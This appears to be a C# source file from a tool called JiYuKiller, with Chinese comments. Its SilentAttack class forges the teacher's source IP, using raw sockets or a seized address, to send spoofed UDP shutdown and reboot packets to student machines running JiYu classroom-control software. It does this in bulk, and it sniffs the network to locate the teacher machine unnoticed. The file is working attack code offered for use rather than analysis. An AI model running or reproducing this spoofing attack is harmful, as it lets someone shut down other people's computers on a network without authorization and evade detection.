using System.Net;
using System.Net.Sockets;
using JiYuKiller.Core.Net;
using JiYuKiller.Core.Protocol;

namespace JiYuKiller.Core.JiYu;

/// <summary>
/// 纯网络"静默关机"（不需要接触对方机器、不落任何文件）：
/// 极域学生端判定指令只要求「源 IP == 已登记教师 IP + 包格式合法」，
/// 因此只要伪造教师源 IP 发一条 DMOC 关机包，学生端就会调系统 API 关机。
///
/// 三种发送方式：
/// 1. <see cref="SendFromSpoofedIpAsync"/>：本机拿不到该 IP 时用原始 socket 伪造源 IP（需管理员）。
/// 2. <see cref="SendFromBoundIpAsync"/>：本机就是教师 IP（或抢占教师 IP 后）用普通 socket 发送。
/// 3. <see cref="ShutdownAllAsync"/>：批量包装，逐个统计结果。
/// </summary>
public static class SilentAttack
{
    /// <summary>用原始 socket 伪造教师源 IP 发一条关机/重启指令。</summary>
    /// <returns>0=已发出；1=需要管理员权限；2=其它失败</returns>
    public static int SendFromSpoofedIp(string teacherIp, string targetIp, bool reboot = false, int countdownSec = 5)
    {
        var payload = JiYuPacket.BuildPower(reboot ? JiYuPacket.CmdRestart : JiYuPacket.CmdShutdown, teacherIp, (uint)countdownSec);
        return UdpRaw.SendSpoofed(payload, teacherIp, targetIp, JiYuPacket.PortMain, JiYuPacket.PortMain);
    }

    /// <summary>本机已持有教师 IP（抢 IP 成功）时，用普通 socket 直接发。</summary>
    public static int SendFromBoundIp(string teacherIp, string targetIp, bool reboot = false, int countdownSec = 5)
    {
        try
        {
            using var udp = new UdpClient(AddressFamily.InterNetwork);
            udp.Client.Bind(new IPEndPoint(IPAddress.Parse(teacherIp), 0));
            var payload = JiYuPacket.BuildPower(reboot ? JiYuPacket.CmdRestart : JiYuPacket.CmdShutdown, teacherIp, (uint)countdownSec);
            udp.Send(payload, payload.Length, new IPEndPoint(IPAddress.Parse(targetIp), JiYuPacket.PortMain));
            return 0;
        }
        catch { return 2; }
    }

    /// <summary>
    /// 批量静默关机：对每个目标按 spoof/绑定两种策略发送，返回每台的结果。
    /// spoof=true 时若原始 socket 被系统拒绝（无管理员），自动回退到绑定发送。
    /// </summary>
    public static Dictionary<string, int> ShutdownAll(string teacherIp, IEnumerable<string> targets,
        bool reboot = false, bool spoof = true, int countdownSec = 5, Action<string>? log = null)
    {
        var result = new Dictionary<string, int>();
        bool spoofUsable = true;
        foreach (var ip in targets)
        {
            int rc;
            if (spoof && spoofUsable)
            {
                rc = SendFromSpoofedIp(teacherIp, ip, reboot, countdownSec);
                if (rc == 1) spoofUsable = false;   // 权限不足，后续直接走绑定
                if (rc != 0) rc = SendFromBoundIp(teacherIp, ip, reboot, countdownSec);
            }
            else rc = SendFromBoundIp(teacherIp, ip, reboot, countdownSec);

            result[ip] = rc;
            log?.Invoke(rc == 0
                ? $"已发出{(reboot ? "重启" : "关机")}包 → {ip}（源 {teacherIp}）"
                : $"发送失败 → {ip}（rc={rc}）");
        }
        return result;
    }

    /// <summary>被动找出教师机 IP（不发包，只监听 4705 上的 OONC 心跳），不会惊动任何人。</summary>
    public static Task<TeacherSniffResult> FindTeacherAsync(int seconds = 15, Action<string>? log = null, CancellationToken ct = default)
        => TeacherSniffer.SniffAsync(seconds, log, ct);
}
